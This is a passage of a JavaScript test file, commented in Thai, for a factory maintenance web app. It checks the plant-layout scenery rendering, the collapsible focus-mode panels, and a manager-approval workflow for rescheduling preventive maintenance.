  const r = require("child_process").spawnSync(process.execPath, ["tools/obj_inspect.js", "--selftest"], { encoding: "utf8" });
  assert.strictEqual(r.status, 0, "tools/obj_inspect.js --selftest ต้องผ่าน: " + r.stderr + r.stdout);
  assert.ok(/selftest OK/.test(r.stdout));
}

/* ═══ ผังโรงงาน: ฉากจากโมเดล SketchUp (SCENERY) — ไม่แตะเครื่องในทะเบียน ═══ */
if (fs.readFileSync("gas/plant_layout.html", "utf8").includes("SCENERY:BEGIN")) {
  const cp = require("child_process");
  const r = cp.spawnSync(process.execPath, ["tools/obj_to_scenery.js", "--selftest"], { encoding: "utf8" });
  assert.strictEqual(r.status, 0, "tools/obj_to_scenery.js --selftest ต้องผ่าน: " + r.stderr + r.stdout);

  const layoutSrc = fs.readFileSync("gas/plant_layout.html", "utf8"), plant = fs.readFileSync("gas/plant.html", "utf8");
  assert.strictEqual((layoutSrc.match(/\/\* SCENERY:BEGIN/g) || []).length, 1);
  assert.strictEqual((layoutSrc.match(/\/\* SCENERY:END \*\//g) || []).length, 1, "เครื่องหมายต้นปลายบล็อกอย่างละหนึ่ง (เครื่องมือ --apply ใช้หาที่เขียนทับ)");
  const ctx = {};
  vm.runInNewContext(layoutSrc + ";this.out = { LAYOUT, SCENERY, BLD_W, BLD_H };", ctx);
  const { LAYOUT, SCENERY, BLD_W, BLD_H } = JSON.parse(JSON.stringify(ctx.out));
  assert.ok(SCENERY.length > 50, "มีฉากจากโมเดล (ชั้นวาง 9 แถว + ฐานเสา 83 ต้น + ฯลฯ)");
  const kinds = new Set(["rack", "col", "conv", "pallet", "tank", "gen"]);
  SCENERY.forEach((c, i) => {
    assert.ok(kinds.has(c.k), "ชนิดฉากที่ไม่รู้จัก #" + i + ": " + c.k);
    assert.ok([c.x0, c.y0, c.x1, c.y1, c.h].every(Number.isFinite) && c.x1 > c.x0 && c.y1 > c.y0 && c.h > 0, "ขนาดฉาก #" + i + " ต้องเป็นตัวเลขและมีปริมาตร");
    assert.ok(c.x0 > -2 && c.y0 > -2 && c.x1 < BLD_W + 2 && c.y1 < BLD_H + 12, "ฉาก #" + i + " (" + c.k + ") ต้องอยู่ในกรอบผัง (ไม่ดันขอบภาพให้กว้างขึ้นเงียบ ๆ)");
  });
  const cnt = (k) => SCENERY.filter((c) => c.k === k).length;
  assert.deepStrictEqual([cnt("rack"), cnt("col"), cnt("conv"), cnt("tank"), cnt("gen"), cnt("pallet")], [9, 83, 1, 2, 1, 2]);
  assert.ok(!SCENERY.some((c) => (c.x1 - c.x0) > 60), "ไม่มีก้อนฉากยักษ์ที่เกิดจากรวมผิดชิ้น");
  // ฉากต้องไม่ทับเครื่องในทะเบียน: ไม่มีเครื่องใดวางจุดอ้างอิงอยู่ในก้อนฉากที่เป็นของทึบ (ยกเว้นฐานเสา)
  LAYOUT.forEach((m) => SCENERY.filter((c) => c.k !== "col").forEach((c) => assert.ok(!(m.x >= c.x0 && m.x <= c.x1 && m.y >= c.y0 && m.y <= c.y1), m.id + " ถูกฉาก " + c.k + " ทับ")));
  assert.strictEqual(LAYOUT.length, 26, "ตำแหน่งเครื่องจักรเดิมต้องครบ 26 เครื่อง ไม่ถูกแตะ");

  // ตัววาด: ฉากวาดก่อนเครื่อง ก่อนเส้นการไหล · ขอบ viewBox นับฉากด้วย · สีฉากมีครบทุกธีม
  const d0 = plant.indexOf("function drawScene()"), iScene = plant.indexOf("g += sceneryHtml();", d0), iFlow = plant.indexOf("const M = plantModel(state, MACHINES, STAGES);", d0), iMach = plant.indexOf("order.forEach((m) => {", d0);
  assert.ok(iScene > 0 && iScene < iFlow && iFlow < iMach, "ลำดับวาด: พื้น/โซน/ห้อง → ฉาก → เส้นการไหล → เครื่อง");
  assert.ok(/\.\.\.SCENERY\.map\(\(c\) => c\.x1 \+ 1\)/.test(plant) && /\.\.\.SCENERY\.map\(\(c\) => c\.y1 \+ 1\)/.test(plant), "viewBox ครอบฉาก");
  assert.strictEqual((plant.match(/--sc-top:/g) || []).length, 3, "สีฉากครบทั้ง 3 ธีม (สว่าง/มืดอัตโนมัติ/มืดเลือกเอง)");
  const i0 = plant.indexOf("const SCN_COLOR"), body = plant.slice(i0, plant.indexOf("function drawScene()"));
  const draw = (view, SC) => new Function("SCENERY", "VIEW", "box", "vents", body + "; return sceneryHtml();")(SC, view,
    (x, y, z, w, d, h, top, lit, dark) => "[B" + x + "," + y + "|" + top + "|" + lit + "]", (x, y, z, w, h, n) => "[V" + n + "]");
  const sample = [{ k: "rack", x0: 30, y0: 5, x1: 32, y1: 20, h: 6 }, { k: "pallet", x0: 10, y0: 2, x1: 11, y1: 3, h: 1.5 }, { k: "col", x0: 1, y0: 1, x1: 1.5, y1: 1.5, h: 0.6 }];
  const iso = draw("iso", sample), top = draw("top", sample);
  assert.ok(iso.indexOf("[B1,1|") < iso.indexOf("[B10,2|") && iso.indexOf("[B10,2|") < iso.indexOf("[B30,5|"), "เรียงไกล→ใกล้ตาม x0+y0 (เสา → พาเลท → ชั้นวาง)");
  assert.ok(iso.includes("var(--sc-w-top)|var(--sc-w-lit)") && iso.includes("var(--sc-top)|var(--sc-lit)"), "พาเลทใช้โทนอุ่น ชั้นวางโทนเขียวเทา");
  assert.ok(iso.includes("[V3]") && !top.includes("[V"), "คานคั่นชั้นเฉพาะชั้นวางในมุมไอโซ (มุมบนไม่มีความสูง)");
  assert.strictEqual(draw("iso", []), "", "ไม่มีฉาก = ไม่วาดอะไร (ผังที่ยังไม่มีโมเดลใช้งานได้ปกติ)");
  assert.ok(!/class="mc"/.test(body), "ฉากไม่ใช่ <g class=\"mc\"> — กดไม่ได้ ไม่มีสถานะ");
}

/* ═══ ผังโรงงาน: โหมดโฟกัส — แผงรอบ ๆ พับเก็บได้ เห็นผังกับสถานะก่อน ═══ */
{
  const plant = fs.readFileSync("gas/plant.html", "utf8");
  // โครงหน้า: แผงที่พับได้ครบ · คำอธิบายสีย้ายไปใต้ผัง (ไม่ซ่อนไปกับคอลัมน์ซ้าย)
  const tagOf = (id) => (plant.match(new RegExp('<[^>]*id="' + id + '"[^>]*>')) || [""])[0];
  ["flowCard", "loginBar", "offPanel", "detailCard", "listCol", "infoFoot"].forEach((id) => assert.ok(/class="[^"]*\bfold\b/.test(tagOf(id)), id + " ต้องเป็นแผนที่พับได้ (.fold): " + tagOf(id)));
  assert.ok(/\.fold:not\(\.open\) \{ display: none !important; \}/.test(plant) && /\.stage\.solo \{ grid-template-columns: 1fr; \}/.test(plant), "พับ = ซ่อนจริงแม้ .demo/.card ตั้ง display ไว้ · ผังเต็มความกว้างเมื่อพับรายชื่อ");
  assert.ok(plant.indexOf('class="legend mapleg"') > plant.indexOf('id="zFit"') && plant.indexOf('class="legend mapleg"') < plant.indexOf('id="detailCard"'), "คำอธิบายสีอยู่ใต้ผัง");
  assert.ok(!/<h2>สัญลักษณ์<\/h2>/.test(plant), "ไม่มีการ์ดสัญลักษณ์เก่าในคอลัมน์ซ้ายที่พับได้");
  assert.ok(/draw\(\) \{\s*drawScene\(\); drawList\(\); drawTally\(\); drawStages\(\); drawDetail\(\); drawPanelBar\(\);/.test(plant), "วาดแถบปุ่มทุกครั้งที่ข้อมูลเปลี่ยน");
  assert.ok(plant.includes('if (!LAYOUT.some((m) => m.id === sel)) sel = "";'), "ไม่เลือกเครื่องใดไว้ล่วงหน้า");
  assert.ok(/function pick\(id, byUser\) \{\s*sel = id;\s*if \(byUser && id\) \{ OPEN\.detail = true; savePanels\(\); \}/.test(plant), "กดเครื่อง = เปิดรายละเอียดให้เอง");

  // รันตัวจริง: แถบปุ่ม + ปุ่มเครื่องที่หยุดเสีย + จำค่า
  const i0 = plant.indexOf("const PANELS = ["), code = plant.slice(i0, plant.indexOf("function pick(id, byUser)"));
  const els = {};
  const el = (id) => els[id] || (els[id] = { id, hidden: false, innerHTML: "", cls: new Set(), classList: { toggle(c, on) { on ? els[id].cls.add(c) : els[id].cls.delete(c); } }, addEventListener(t, f) { els[id]["on" + t] = f; } });
  const store = {};
  const mk = (st, me, offHidden, throwStorage) => {
    store.v = throwStorage ? undefined : store.v;
    return new Function("$", "esc", "MACHINES", "state", "localStorage", "pick", "drawDetail", "ME", "sel", code +
      "; return { PANELS, getOpen: () => OPEN, setOpen: (o) => { OPEN = o; }, drawPanelBar, togglePanel };")(
      (s) => (s === ".stage" ? el("stage") : s === "#offPanel" ? Object.assign(el("#offPanel"), { hidden: offHidden }) : el(s)),
      (s) => String(s).replace(/[&<>"]/g, (c) => ({ "&": "&amp;", "<": "&lt;", ">": "&gt;", '"': "&quot;" }[c])),
      [{ id: "a", n: "Ext <1>" }, { id: "b", n: "Cut" }, { id: "c", n: "Mix" }], st,
      throwStorage ? { getItem() { throw new Error("blocked"); }, setItem() { throw new Error("blocked"); } } : { getItem: () => store.v || null, setItem: (k, v) => { store.v = v; } },
      () => {}, () => {}, me, "a");
  };
  // สถานะ: a หยุดเสีย · b หยุดตามแผนผลิต (ไม่ใช่ของเสีย) · c เดิน
  const api = mk({ a: "stop", b: "prod", c: "run" }, null, true);
  api.drawPanelBar();
  let bar = els["#panelBar"].innerHTML;
  assert.ok(bar.includes('data-id="a"') && !bar.includes('data-id="b"') && !bar.includes('data-id="c"'), "ปุ่มแดงเฉพาะเครื่องหยุดเสีย (หยุดตามแผนไม่ใช่เรื่องด่วน)");
  assert.ok(bar.includes("Ext &lt;1&gt;") && !bar.includes("Ext <1>"), "ชื่อเครื่อง escape");
  assert.ok(bar.includes('data-panel="list"') && bar.includes('data-panel="flow"') && bar.includes('data-panel="login"') && bar.includes('data-panel="info"'), "ปุ่มเปิดแผงครบ");
  assert.ok(!bar.includes('data-panel="off"'), "ไม่มีรายการเครื่องที่ยังไม่ได้วางตำแหน่ง = ไม่มีปุ่มนั้น");
  assert.ok(els["stage"].cls.has("solo") && ["#listCol", "#flowCard", "#detailCard", "#loginBar", "#offPanel", "#infoFoot"].every((s) => !els[s].cls.has("open")), "เริ่มต้นพับหมด: ผังเต็มความกว้าง");
  // เปิดแผง: ปุ่มกดอยู่ · แผงขึ้น · ผังไม่เต็มกว้างเมื่อเปิดรายชื่อ · จำค่าไว้
  api.togglePanel("list"); api.togglePanel("flow");
  assert.ok(els["#listCol"].cls.has("open") && els["#flowCard"].cls.has("open") && !els["stage"].cls.has("solo"));
  assert.ok(/data-panel="list" aria-pressed="true"/.test(els["#panelBar"].innerHTML));
  assert.deepStrictEqual(JSON.parse(store.v), { list: true, flow: true }, "จำแผนที่เปิดไว้ในเครื่อง");
  assert.ok(mk({}, null, true).getOpen().list === true, "เปิดหน้าใหม่ = แผนที่เปิดไว้ยังเปิดอยู่");
  api.togglePanel("list");
  assert.ok(!els["#listCol"].cls.has("open") && els["stage"].cls.has("solo"), "ปิดรายชื่อ = ผังกลับเต็มกว้าง");
  // ไม่มีเครื่องหยุดเสีย = บอกว่าปกติ · ล็อกอินแล้วไม่มีปุ่มเข้าสู่ระบบ · มีรายการที่ยังไม่ได้วางตำแหน่ง = มีปุ่ม
  const ok = mk({ a: "run", b: "run", c: "run" }, { name: "ช่าง" }, false);
  ok.drawPanelBar();
  bar = els["#panelBar"].innerHTML;
  assert.ok(bar.includes("ไม่มีเครื่องหยุดเสีย") && !bar.includes('data-panel="login"') && bar.includes('data-panel="off"'));
  // ที่เก็บของเบราว์เซอร์ใช้ไม่ได้ (หน้าต่างส่วนตัว) ก็ยังทำงาน
  const nb = mk({ a: "stop" }, null, true, true);
  nb.drawPanelBar(); nb.togglePanel("flow");
  assert.ok(els["#flowCard"].cls.has("open"), "จำค่าไม่ได้ก็ยังเปิด/ปิดแผงได้");
}

/* ═══ อนุมัติการเลื่อนแผน PM — หัวหน้าขอ ผู้จัดการอนุมัติ ═══
   เดิมหัวหน้าซ่อมบำรุงกดเลื่อนแล้วมีผลทันที ผู้จัดการเห็น Compliance ตกทีหลังโดยไม่รู้สาเหตุ
   กฎใหม่: คำขอไม่ทับวันที่วางแผนเดิม · มีแต่ ADMIN ที่อนุมัติ/ตีกลับได้ · ADMIN กดเอง = อนุมัติในตัว */
{
  const gas = {};
  vm.runInNewContext(fs.readFileSync("gas/Code.gs", "utf8"), gas);
  const H = gas.PMCAL_HEAD;
  const at = (h) => H.indexOf(h);

  const dstr = (d) => {
    const p = (n) => String(n).padStart(2, "0");
    return `${d.getFullYear()}-${p(d.getMonth() + 1)}-${p(d.getDate())}`;
  };
  const day = (v) => (v ? dstr(new Date(v)) : "");
  /* ต้องเช็คข้าม realm — Date ที่สร้างใน vm ไม่ใช่ instance ของ Date ของไฟล์เทสต์ */
  const isDate = (v) => Object.prototype.toString.call(v) === "[object Date]";

  /* ชีตปลอมที่รองรับสิ่งที่โค้ดใช้จริง — อ่านทั้งชีต · เขียนช่องเดียว · ต่อแถว · เติมหัวคอลัมน์ */
  const mkSheet = (head, rows) => {
    const data = [head.slice()].concat(rows.map((r) => r.slice()));
    const sheet = {
      data,
      getLastRow: () => data.length,
      getLastColumn: () => (data[0] || []).length,
      getDataRange: () => ({ getValues: () => data.map((r) => r.slice()) }),
      setFrozenRows: () => sheet,
      getRange: (r, c, nr, nc) => ({
        getValues: () => data.slice(r - 1, r - 1 + (nr || 1)).map((row) => row.slice(c - 1, c - 1 + (nc || 1))),
        setValue(v) { data[r - 1][c - 1] = v; return this; },
        setValues(vs) {
          vs.forEach((row, i) => {
            data[r - 1 + i] = data[r - 1 + i] || [];
            row.forEach((v, j) => { data[r - 1 + i][c - 1 + j] = v; });
          });
          return this;
        },
        setFontWeight() { return this; },
        setBackground() { return this; },
      }),
    };
    return sheet;
  };

  const USERS = {
    tech: { name: "ช่างชล", role: "TECH" },
    lead: { name: "หัวหน้าเอ", role: "LEAD" },
    boss: { name: "ผู้จัดการบี", role: "ADMIN" },
  };
  Object.assign(gas, {
    Logger: { log: () => {} },
    canonical_: (v) => String(v || "").trim(),
    Session: { getScriptTimeZone: () => "Asia/Bangkok" },
    Utilities: {
      formatDate: (d, tz, f) => (f === "yyyy-MM-dd HH:mm"
        ? dstr(d) + " " + String(d.getHours()).padStart(2, "0") + ":" + String(d.getMinutes()).padStart(2, "0")
        : dstr(d)),
      formatString: (f, y, m) => `${y}-${String(m).padStart(2, "0")}`,
    },
    SpreadsheetApp: { flush: () => {} },
    LockService: { getScriptLock: () => ({ waitLock: () => {}, releaseLock: () => {} }) },
    cfg_: (k, d) => d,
    holidaysOfMonth_: () => ({}),
    clearCache: () => {},
    requireAuth_: (tk, min) => {
      const u = USERS[tk];
      if (!u) throw new Error("ต้องเข้าสู่ระบบก่อน");
      if (min && (gas.RANK[u.role] || 0) < (gas.RANK[min] || 0)) throw new Error("บัญชีนี้ไม่มีสิทธิ์ทำรายการนี้");
      return u;
    },
  });

  const row = (o) => H.map((h) => (o[h] !== undefined ? o[h] : ""));
  const seed = () => [
    row({ "รหัส": "PM-1", "เครื่องจักร": "Cut-Slot 1", "งาน PM": "ล้างฟิลเตอร์",
          "วันที่วางแผน": new Date(2026, 11, 1), "สถานะ": "วางแผนไว้", "ผู้รับผิดชอบ": "ช่างชล" }),
    row({ "รหัส": "PM-2", "เครื่องจักร": "Cut-Slot 1", "งาน PM": "เปลี่ยนน้ำมันเกียร์",
          "วันที่วางแผน": new Date(2026, 11, 5), "สถานะ": "เสร็จแล้ว" }),
  ];

  let sh, audits;
  const setup = (rows) => {
    sh = mkSheet(H, rows || seed());
    audits = [];
    gas.pmCalSheet_ = () => sh;
    gas.writeAudit_ = (a, t, d, who) => audits.push({ a, t, who });
    return sh;
  };
  const cell = (id) => {
    const r = sh.data.find((x, i) => i > 0 && x[at("รหัส")] === id);
    const o = {};
    H.forEach((h, i) => { o[h] = r[i]; });
    return o;
  };
  const ids = () => sh.data.slice(1).map((x) => x[at("รหัส")]);

  // ── 1) หัวหน้ายื่นคำขอ: แผนไม่ขยับ ยังไม่ออกรายการชดเชย แต่เก็บคำขอครบ ──
  setup();
  const ask = gas.apiPmReschedule("lead", "PM-1", "2026-12-15", "สายการผลิตไม่หยุด");
  assert.strictEqual(ask.pending, true, "คนที่อนุมัติไม่ได้ → ต้องเป็นคำขอ ไม่ใช่เลื่อนจริง");
  assert.strictEqual(ask.newId, undefined, "ยังไม่มีการสร้างรายการชดเชย");
  let p = cell("PM-1");
  assert.strictEqual(p["สถานะ"], "รออนุมัติเลื่อน");
  assert.strictEqual(day(p["วันที่วางแผน"]), "2026-12-01", "วันที่วางแผนต้องไม่ขยับก่อนอนุมัติ");
  assert.strictEqual(day(p["วันที่ขอเลื่อนไป"]), "2026-12-15", "เก็บวันที่ขอไว้ให้ผู้จัดการเห็น");
  assert.strictEqual(p["ผู้ขอเลื่อน"], "หัวหน้าเอ");
  assert.ok(isDate(p["เวลาที่ขอเลื่อน"]), "ต้องมีเวลาที่ยื่นคำขอ");
  assert.strictEqual(p["เหตุผลที่เลื่อน"], "สายการผลิตไม่หยุด", "เหตุผลต้องติดไปกับแถว ไม่ใช่แค่ใน Audit");
  assert.deepStrictEqual(ids(), ["PM-1", "PM-2"], "ยังไม่มีแถวใหม่ในปฏิทิน");
  assert.ok(audits.length === 1 && /ขอเลื่อน/.test(audits[0].a) && audits[0].who === "หัวหน้าเอ");

  // ── 2) ยื่นซ้ำ / แก้ทั้งที่ไม่รออนุมัติ / ยกเลิกทิ้งคำขอ — ท าไม่ได้ ──
  assert.throws(() => gas.apiPmReschedule("lead", "PM-1", "2026-12-20", "อีกที"), /รอผู้จัดการอนุมัติ/, "คำขอซ้อนต้องถูกกัน");
  assert.throws(() => gas.apiPmUpdate("lead", "PM-1", { status: "เสร็จแล้ว" }), /รอผู้จัดการอนุมัติ/, "รออนุมัติอยู่ ห้ามปิดงานทับคำขอ");
  assert.throws(() => gas.apiPmCancel("lead", "PM-1", "ไม่ทำแล้ว", "หัวหน้าเอ"), /รอผู้จัดการอนุมัติ/, "ห้ามยกเลิกทิ้งคำขอที่ยังไม่อนุมัติ");
  assert.strictEqual(cell("PM-1")["สถานะ"], "รออนุมัติเลื่อน", "คำสั่งที่ถูกปฏิเสธต้องไม่เขียนอะไรเลย");

  // ── 3) อนุมัติ/ตีกลับ: เฉพาะ ADMIN ──
  assert.throws(() => gas.apiPmApprove("lead", "PM-1"), /ไม่มีสิทธิ์/, "หัวหน้าอนุมัติเองไม่ได้");
  assert.throws(() => gas.apiPmReject("lead", "PM-1", "ไม่ให้"), /ไม่มีสิทธิ์/, "ตีกลับก็ต้องเป็นผู้จัดการ");

  // ── 4) ผู้จัดการอนุมัติ → แผนย้ายจริง มีรายการชดเชย มีชื่อผู้อนุมัติ ──
  const ok = gas.apiPmApprove("boss", "PM-1");
  assert.strictEqual(ok.when, "2026-12-15");
  p = cell("PM-1");
  assert.strictEqual(p["สถานะ"], "เลื่อน");
  assert.strictEqual(p["ผู้อนุมัติ"], "ผู้จัดการบี");
  assert.ok(isDate(p["เวลาอนุมัติ"]), "ต้องบันทึกเวลาที่อนุมัติ");
  const comp = cell(ok.newId);
  assert.ok(isDate(comp["วันที่วางแผน"]));
  assert.strictEqual(day(comp["วันที่วางแผน"]), "2026-12-15", "รายการชดเชยอยู่วันที่ขอ");
  assert.strictEqual(comp["สถานะ"], "วางแผนไว้");
  assert.strictEqual(day(comp["ชดเชยจากวันที่"]), "2026-12-01", "จำวันที่เดิมได้");
  assert.strictEqual(comp["เหตุผลที่เลื่อน"], "สายการผลิตไม่หยุด", "เหตุผลติดไปกับรายการชดเชย");
  assert.strictEqual(comp["ผู้รับผิดชอบ"], "ช่างชล", "ผู้รับผิดชอบเดิมต้องตามไปด้วย");
  assert.deepStrictEqual(ids().length, 3);
  assert.ok(audits.some((a) => /อนุมัติเลื่อน/.test(a.a) && a.who === "ผู้จัดการบี" && /หัวหน้าเอ/.test(a.t)), "Audit ต้องบอกว่าใครอนุมัติคำขอของใคร");
  assert.throws(() => gas.apiPmApprove("boss", "PM-1"), /ไม่มีคำขอเลื่อนรออนุมัติ/, "อนุมัติซ้ำไม่ได้");

  // ── 5) ผู้จัดการกดเลื่อนเอง = อนุมัติในตัว (ไม่ให้ระบบขวางงานของคนที่มีสิทธิ์) ──
  setup();
  const self = gas.apiPmReschedule("boss", "PM-1", "2026-12-18", "รวมกับงานอื่น");
  assert.strictEqual(self.approved, true);
  assert.strictEqual(self.pending, undefined);
  p = cell("PM-1");
  assert.strictEqual(p["สถานะ"], "เลื่อน");
  assert.strictEqual(p["ผู้อนุมัติ"], "ผู้จัดการบี", "ต้องบันทึกว่าใครอนุมัติ แม้จะเป็นคนเดียวกัน");
  assert.ok(audits.some((a) => /อนุมัติโดยตัวเอง/.test(a.a)), "Audit ต้องแยกให้ออกว่าอนุมัติเอง");
  assert.ok(isDate(cell(self.newId)["วันที่วางแผน"]));

  // ── 6) ตีกลับ: แผนกลับวันเดิม ไม่มีรายการชดเชย และต้องมีเหตุผล ──
  setup();
  gas.apiPmReschedule("lead", "PM-1", "2026-12-15", "รออะไหล่");
  assert.throws(() => gas.apiPmReject("boss", "PM-1", "  "), /ต้องระบุเหตุผล/, "ตีกลับเงียบ ๆ ไม่ได้");
  assert.throws(() => gas.apiPmReject("boss", "PM-1", "ก".repeat(201)), /ไม่เกิน 200/);
  const rej = gas.apiPmReject("boss", "PM-1", " ให้ทำรวมรอบหน้า ");
  assert.strictEqual(rej.ok, true);
  p = cell("PM-1");
  assert.strictEqual(p["สถานะ"], "วางแผนไว้", "ตีกลับแล้วแผนกลับมาทำได้ตามเดิม");
  assert.strictEqual(day(p["วันที่วางแผน"]), "2026-12-01");
  assert.strictEqual(p["เหตุผลที่ไม่อนุมัติ"], "ให้ทำรวมรอบหน้า", "เก็บเหตุผลที่ตีกลับ (ตัดช่องว่างแล้ว)");
  assert.strictEqual(p["ผู้อนุมัติ"], "ผู้จัดการบี");
  assert.deepStrictEqual(ids(), ["PM-1", "PM-2"], "ตีกลับต้องไม่สร้างแถวใหม่");
  // ยื่นใหม่ได้หลังถูกตีกลับ (คำขอเดิมไม่บล็อก)
  assert.strictEqual(gas.apiPmReschedule("lead", "PM-1", "2026-12-22", "รอบใหม่").pending, true);

  // ── 7) กันเหลี่ยมเดิมที่เคยหลุด: เลื่อนรายการที่ยกเลิกไปแล้ว ──
  setup([row({ "รหัส": "PM-3", "เครื่องจักร": "Cut-Slot 1", "งาน PM": "ล้างถัง",
               "วันที่วางแผน": new Date(2026, 11, 2), "สถานะ": "ยกเลิก" })]);
  assert.throws(() => gas.apiPmReschedule("lead", "PM-3", "2026-12-09", "ย้าย"), /ยกเลิกไปแล้ว/, "ยกเลิกแล้วห้ามกลับมามีชีวิตด้วยการเลื่อน");

  /* ── 7.2) รายการที่เริ่มทำแล้ว: คนที่อนุมัติไม่ได้ยื่นคำขอไม่ได้
     เพราะการตีกลับต้องคืนสถานะเดิม ซึ่งถ้าไม่เก็บสถานะก่อนขอเพิ่มก็ต้องคืนเป็น "วางแผนไว้"
     (= ลบ "กำลังทำ" ทิ้ง) — ให้ผู้จัดการเลื่อนให้แทน ซึ่งเลื่อนได้ทุกสถานะ ── */
  setup([row({ "รหัส": "PM-4", "เครื่องจักร": "Cut-Slot 1", "งาน PM": "ตั้งแรงดัน",
               "วันที่วางแผน": new Date(2026, 11, 3), "สถานะ": "กำลังทำ" })]);
  assert.throws(() => gas.apiPmReschedule("lead", "PM-4", "2026-12-19", "ย้าย"), /เริ่มทำแล้ว/);
  assert.strictEqual(cell("PM-4")["สถานะ"], "กำลังทำ", "คำขอที่ถูกปฏิเสธต้องไม่แตะแถว");
  assert.strictEqual(gas.apiPmReschedule("boss", "PM-4", "2026-12-19", "ย้าย").approved, true,
    "ผู้จัดการเลื่อนงานที่เริ่มทำแล้วได้");
  assert.strictEqual(cell("PM-4")["สถานะ"], "เลื่อน");

  // ── 8) ปฏิทิน: คิวอนุมัติส่งให้เฉพาะคนที่อนุมัติได้ · สถานะใหม่ต้องอยู่ในรายการ ──
  setup();
  gas.apiPmReschedule("lead", "PM-1", "2026-12-15", "รออะไหล่");
  const cal = gas.apiPmCalendar("boss", 2026, 12);
  assert.strictEqual(cal.canApprove, true);
  assert.strictEqual(cal.pending.length, 1);
  assert.deepStrictEqual([cal.pending[0].id, cal.pending[0].reqDate, cal.pending[0].reqBy],
                         ["PM-1", "2026-12-15", "หัวหน้าเอ"], "คิวต้องบอกว่าขอเลื่อนไปเมื่อไร ใครขอ");
  assert.ok(cal.statuses.indexOf("รออนุมัติเลื่อน") > -1, "หน้าจอวาดสถานะจากรายการนี้");
  const calLead = gas.apiPmCalendar("lead", 2026, 12);
  assert.strictEqual(calLead.canApprove, false);
  assert.strictEqual(calLead.pending.length, 0, "ช่างไม่ต้องเห็นคิวอนุมัติของทั้งโรงงาน");
  assert.strictEqual(calLead.pendingTotal, 0);

  // ── 8b) กดรายการในปฏิทินแล้วเห็นหัวข้อตรวจ (อ่านอย่างเดียว ช่างเรียกได้) ──
  {
    const keep = gas.readSheet_;
    gas.readSheet_ = () => [{ "เครื่องจักร": "Cut-Slot 1", "งาน PM": "ล้างฟิลเตอร์", "รอบ (วัน)": 30,
                              "หัวข้อตรวจ": "ตรวจแรงดัน | 6-8 bar\nเป่าฝุ่น" }];
    const c1 = gas.apiPmChecklist("tech", "PM-1");
    assert.deepStrictEqual(JSON.parse(JSON.stringify(c1.items)), [{ text: "ตรวจแรงดัน", spec: "6-8 bar" }, { text: "เป่าฝุ่น", spec: "" }]);
    assert.strictEqual(c1.cycle, 30);
    assert.strictEqual(gas.apiPmChecklist("tech", "PM-2").items.length, 0, "งานที่ไม่มีหัวข้อในแผน = รายการว่าง ไม่ error");
    assert.throws(() => gas.apiPmChecklist("tech", "PM-999"), /ไม่พบรายการ PM/);
    assert.throws(() => gas.apiPmChecklist("nobody", "PM-1"), /เข้าสู่ระบบ/);
    gas.readSheet_ = keep;
  }

  // ── 9) ชีตเก่า 13 คอลัมน์: เติมหัวใหม่เองตอนแตะครั้งแรก ไม่ต้องรอ upgradeSheet ──
  {
    const gas2 = {};
    vm.runInNewContext(fs.readFileSync("gas/Code.gs", "utf8"), gas2);
    const OLDH = gas.PMCAL_HEAD.slice(0, 13);
    const sh2 = mkSheet(OLDH, [OLDH.map((h, i) => (i === 0 ? "PM-9" : ""))]);
    Object.assign(gas2, {
      ss_: () => ({ getSheetByName: (n) => (n === gas2.SHEET_PMCAL ? sh2 : null) }),
      Utilities: gas.Utilities, Session: gas.Session, Logger: { log: () => {} },
    });
    const out = gas2.pmCalSheet_();
    assert.strictEqual(out.data[0].length, gas2.PMCAL_HEAD.length, "หัวคอลัมน์ต้องครบ");
    assert.deepStrictEqual(Array.from(out.data[0].slice(13)), Array.from(gas2.PMCAL_HEAD.slice(13)),
      "ต้องเติมต่อท้ายตามลำดับ ไม่แทรกกลาง");
    assert.strictEqual(out.data[1][0], "PM-9", "ข้อมูลเดิมต้องไม่ถูกแตะ");
  }

  // ── 10) หน้าจอ: แถบคิว · กล่องอนุมัติ/ตีกลับ · สิทธิ์มาจาก server ──
  {
    const app = fs.readFileSync("gas/app.html", "utf8"), idx = fs.readFileSync("gas/index.html", "utf8");
    assert.ok(idx.includes('id="pmPendingBar"') && idx.includes('id="pmApproveBox"') && idx.includes('id="pmRejectReason"'), "ต้องมีที่ให้ผู้จัดการอนุมัติบนหน้า PM");
    assert.ok(/const pmCanApprove = \(\) => !!pmCal\.canApprove/.test(app), "สิทธิ์อนุมัติต้องถามจาก server ไม่ใช่ role ในเครื่อง");
    assert.ok(/gsAuth\("apiPmApprove", id\)/.test(app) && /gsAuth\("apiPmReject", id, reason\)/.test(app), "ปุ่มต้องเรียก API ที่มีจริง");
    assert.ok(app.includes("data-pmapprove=") && app.includes("approvePmItem(ap.dataset.pmapprove)"), "อนุมัติได้จากแถบคิวโดยไม่ต้องเปิดหน้าต่าง");
    assert.ok(/res && res\.pending/.test(app), "ฝั่งหน้าจอต้องแยกให้ออกว่ารายการนี้เป็นแค่คำขอ");
    assert.ok(/function paintPmApprove\(x\)/.test(app) && app.includes('$("#pmApproveBox").hidden = !(pending && can)'), "กล่องอนุมัติขึ้นเฉพาะรายการที่รออนุมัติและคนที่อนุมัติได้");
  }

  // ── 11) แถบคิว: วาดเมื่อมีคำขอ และต้องไม่วาดให้คนที่อนุมัติไม่ได้เลย ──
  {
    const box = { hidden: null, innerHTML: "", classList: { toggle(name, force) { box.hidden = force; } } };
    const prevQ = sandbox.document.querySelector;
    sandbox.document.querySelector = (sel) => (sel === "#pmPendingBar" ? box : null);
    sandbox.setPmCal({ items: [], summary: {}, machines: [], statuses: [], canApprove: true, pendingTotal: 1,
      pending: [{ id: "PM-1", machine: "Cut-Slot 1", task: "ล้างฟิลเตอร์", planned: "2026-12-01",
                  reqDate: "2026-12-15", reqBy: "หัวหน้าเอ", reqAt: "2026-11-16 09:00", reason: "รออะไหล่" }] });
    renderPmPending();
    assert.strictEqual(box.hidden, false, "มีคำขอ → แถบต้องขึ้น");
    assert.ok(box.innerHTML.includes("data-pmapprove=\"PM-1\"") && box.innerHTML.includes("อนุมัติ"), "แถบต้องมีปุ่มอนุมัติของรายการนั้น");
    assert.ok(box.innerHTML.includes("รออะไหล่"), "ต้องเห็นเหตุผลก่อนกดอนุมัติ");

    box.innerHTML = "";
    sandbox.setPmCal({ items: [], summary: {}, machines: [], statuses: [], canApprove: false, pending: [], pendingTotal: 0 });
    renderPmPending();
    assert.strictEqual(box.hidden, true, "ไม่มีคิว → ซ่อน");
    assert.strictEqual(box.innerHTML, "", "ห้ามวาดคิวให้คนที่อนุมัติไม่ได้ แม้ข้อมูลจะหลุดมา");
    sandbox.document.querySelector = prevQ;
  }
}

/* ═══ แยกเคสอะไหล่ส่งซ่อมภายนอก ═══
